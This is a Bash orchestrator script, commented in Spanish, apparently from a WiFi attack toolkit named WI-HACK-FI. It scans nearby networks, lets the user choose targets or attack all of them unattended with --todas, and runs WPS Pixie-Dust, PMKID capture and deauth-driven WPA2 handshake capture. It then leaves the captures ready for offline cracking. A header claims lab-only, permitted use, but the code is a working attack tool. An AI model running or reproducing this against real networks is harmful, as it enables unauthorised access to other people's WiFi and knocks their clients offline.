#!/usr/bin/env bash
# =============================================================================
#  15-auto-auditoria.sh — Auditoria WiFi guiada (orquestador)
# =============================================================================
#  1. Escanea el entorno, clasifica por riesgo + fabricante y exporta el recon
#     (JSON/CSV/HTML/PDF/XLSX).
#  2. Te muestra las redes y ELIGES cuales auditar (o 'todas').
#  3. Para cada objetivo elegido: WPS (opcional), PMKID (clientless) y, si no
#     sale, handshake WPA2 (deauth). Deja las capturas listas para crackear.
#
#  USO RESPONSABLE: solo contra redes propias o con permiso (entorno de lab /
#  academico). lab.sh pide aceptar el uso legal la primera vez.
#
#  Uso:  sudo bash 15-auto-auditoria.sh [--pasivo] [--todas] [--wps]
#                                       [--pmkid-seg N] [--hs-intentos N]
#     --pasivo        solo recon + export, no ataca nada
#     --todas         ataca TODAS las redes vistas sin preguntar (desatendido)
#     --wps           ademas intenta WPS Pixie-Dust en cada objetivo
#     --pmkid-seg N   segundos de captura PMKID por red (def 45)
#     --hs-intentos N intentos de handshake si falla el PMKID (def 4)
# =============================================================================
DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"; source "$DIR/lib.sh"; need_root "$@"

PASIVO=0; TODAS=0; HACER_WPS=0; PMKID_SEG=45; HS_INT=4
while [ $# -gt 0 ]; do case "$1" in
  --pasivo) PASIVO=1 ;;
  --todas)  TODAS=1 ;;
  --wps)    HACER_WPS=1 ;;
  --pmkid-seg) shift; PMKID_SEG=${1:-45} ;;
  --hs-intentos) shift; HS_INT=${1:-4} ;;
esac; shift; done

OUT="$DIR/informes"; mkdir -p "$OUT"
STAMP=$(date +%Y%m%d-%H%M%S)
TSV=$(mktemp); RESUMEN="$OUT/auditoria-$STAMP.txt"; : > "$RESUMEN"

echo | tee -a "$RESUMEN"
echo -e "${R}  ===== WI-HACK-FI · AUTO-AUDITORIA (v${WHF_VERSION}) =====${N}" | tee -a "$RESUMEN"
echo | tee -a "$RESUMEN"
log_evento "auto-auditoria INICIO (pasivo=$PASIVO todas=$TODAS wps=$HACER_WPS)"

# --- 1. Recon + export ------------------------------------------------------
info "Escaneando el entorno…" | tee -a "$RESUMEN"
escanear_redes > "$TSV" || { err "No veo redes."; rm -f "$TSV"; exit 1; }
TOTAL=$(wc -l < "$TSV")
FICHEROS=$(exportar_todo "$TSV" "$OUT" "$STAMP")
ok "Vistas $TOTAL redes. Recon exportado (JSON/CSV/HTML/PDF/XLSX)." | tee -a "$RESUMEN"
{ echo; echo "  Redes por riesgo:"
  for n in CRITICO ALTO MEDIO BAJO; do c=$(cut -f7 "$TSV" | grep -c "^$n$"); [ "$c" -gt 0 ] && printf "    %-8s %s\n" "$n" "$c"; done
} | tee -a "$RESUMEN"

if [ "$PASIVO" = 1 ]; then
  warn "Modo --pasivo: solo recon. No se ataca nada." | tee -a "$RESUMEN"
  rm -f "$TSV"; echo; ok "Informe: $RESUMEN"; for f in $FICHEROS; do echo "   $f"; done; exit 0
fi

# --- 2. Elegir objetivos ----------------------------------------------------
mapfile -t LINEAS < "$TSV"
echo | tee -a "$RESUMEN"
printf "   ${C}%-3s %-24s %-18s %-4s %-8s %s${N}\n" "#" "SSID" "BSSID" "CH" "RIESGO" "SEG"
i=0
for ln in "${LINEAS[@]}"; do
  IFS=$'\t' read -r ssid chan sig sec bssid vend nivel nota <<< "$ln"
  [ -z "$bssid" ] && continue
  i=$((i+1))
  printf "   %-3s %-24s %-18s %-4s %-8s %s\n" "$i" "${ssid:0:24}" "$bssid" "$chan" "$nivel" "${sec:0:10}"
done

declare -a ELEGIDOS
if [ "$TODAS" = 1 ]; then
  for n in $(seq 1 "${#LINEAS[@]}"); do ELEGIDOS+=("$n"); done
  info "Modo --todas: auditando las $i redes." | tee -a "$RESUMEN"
else
  echo
  echo -ne "   ${Y}¿Cuáles auditar? números (1,3,5 o 1-4), 'todas', o Enter=cancelar: ${N}"
  read -r sel
  [ -z "$sel" ] && { warn "Cancelado: ningún objetivo."; rm -f "$TSV"; exit 0; }
  if [[ "$sel" =~ ^([Tt]odas|[Aa]ll)$ ]]; then
    for n in $(seq 1 "${#LINEAS[@]}"); do ELEGIDOS+=("$n"); done
  else
    IFS=', ' read -r -a trozos <<< "$sel"
    for t in "${trozos[@]}"; do
      if [[ "$t" =~ ^([0-9]+)-([0-9]+)$ ]]; then
        for n in $(seq "${BASH_REMATCH[1]}" "${BASH_REMATCH[2]}"); do ELEGIDOS+=("$n"); done
      elif [[ "$t" =~ ^[0-9]+$ ]]; then ELEGIDOS+=("$t"); fi
    done
  fi
fi
[ "${#ELEGIDOS[@]}" -eq 0 ] && { warn "Sin objetivos válidos."; rm -f "$TSV"; exit 0; }

# --- 3. Auditar cada objetivo elegido ---------------------------------------
CAPTURAS=0; OBJETIVOS=0
for idx in "${ELEGIDOS[@]}"; do
  ln="${LINEAS[$((idx-1))]:-}"; [ -z "$ln" ] && continue
  IFS=$'\t' read -r ssid chan sig sec bssid vend nivel nota <<< "$ln"
  [ -z "$bssid" ] && continue
  OBJETIVOS=$((OBJETIVOS+1))
  echo | tee -a "$RESUMEN"
  echo -e "${C}  ── [$idx] $ssid ($bssid) ch$chan [$sec] ──${N}" | tee -a "$RESUMEN"
  log_evento "objetivo $ssid/$bssid ch$chan sec=$sec"
  bid=$(echo "$bssid" | tr -d ':' | tr 'A-F' 'a-f')

  if [ "$HACER_WPS" = 1 ]; then
    info "  WPS Pixie-Dust…" | tee -a "$RESUMEN"
    env SSID="$ssid" BSSID="$bssid" CANAL="$chan" bash "$DIR/06-wps.sh" 2>&1 | tail -4 | tee -a "$RESUMEN"
  fi

  info "  PMKID ${PMKID_SEG}s…" | tee -a "$RESUMEN"
  env SSID="$ssid" BSSID="$bssid" CANAL="$chan" bash "$DIR/01-captura-pmkid.sh" "$PMKID_SEG" >/dev/null 2>&1 || true
  if ls "$CAP_DIR"/pmkid-"$bid"-*.hc22000 >/dev/null 2>&1; then
    ok "  PMKID capturado." | tee -a "$RESUMEN"; CAPTURAS=$((CAPTURAS+1))
  else
    warn "  Sin PMKID → handshake (deauth $HS_INT)…" | tee -a "$RESUMEN"
    env SSID="$ssid" BSSID="$bssid" CANAL="$chan" CLIENTE="" bash "$DIR/03-handshake.sh" "$HS_INT" >/dev/null 2>&1 || true
    if ls "$CAP_DIR"/hs-"$bid"-*.hc22000 >/dev/null 2>&1; then
      ok "  Handshake capturado." | tee -a "$RESUMEN"; CAPTURAS=$((CAPTURAS+1))
    else
      warn "  No se logró captura en esta pasada." | tee -a "$RESUMEN"
    fi
  fi
done

echo | tee -a "$RESUMEN"
ok "Hecho: $OBJETIVOS objetivo(s), $CAPTURAS captura(s)." | tee -a "$RESUMEN"
[ "$CAPTURAS" -gt 0 ] && echo -e "${B}  Crackea en el PC:  bash $DIR/crackear-en-pc.sh${N}" | tee -a "$RESUMEN"

# Dejar las tarjetas normales al terminar (hubo fase activa)
bash "$DIR/restaurar-tarjetas.sh" >/dev/null 2>&1 || monitor_off "$IF_ATACA" 2>/dev/null
log_evento "auto-auditoria FIN ($OBJETIVOS obj, $CAPTURAS cap)"
rm -f "$TSV"
echo; ok "Informe: $RESUMEN"
echo -e "${G}  Recon:${N}"; for f in $FICHEROS; do echo "   $f"; done
